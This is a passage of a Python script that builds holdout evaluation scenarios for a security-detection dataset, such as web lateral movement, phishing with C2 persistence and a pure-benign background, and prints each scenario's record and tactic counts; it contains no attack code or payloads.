def _build_h6_pure_benign(train_root: Path, out_root: Path) -> dict[str, Any]:
    b = FullBgScenarioBuilder(
        train_root / "apt29-adfs",
        out_root / "holdout-06-pure-benign-fullbg",
    )
    b.prepare_clean_background()
    return b.finalize()


def build_all() -> None:
    train_root = REPO_ROOT / "train"
    out_root = REPO_ROOT / "data" / "holdout_fullbg"
    out_root.mkdir(parents=True, exist_ok=True)
    builders = [
        _build_h1_web_lateral,
        _build_h2_phish_persist_c2,
        _build_h3_linux_unseen_names,
        _build_h4_ad_xml_unseen_names,
        _build_h5_stealth_lotl_no_keywords,
        _build_h6_pure_benign,
    ]
    for fn in builders:
        info = fn(train_root, out_root)
        print(
            f"{info['scenario']:38s} total={info['total_records']:7d} "
            f"gold={info['gold_ids']:3d} steps={info['steps']} tas={info['tactics']}"
        )


if __name__ == "__main__":
    build_all()
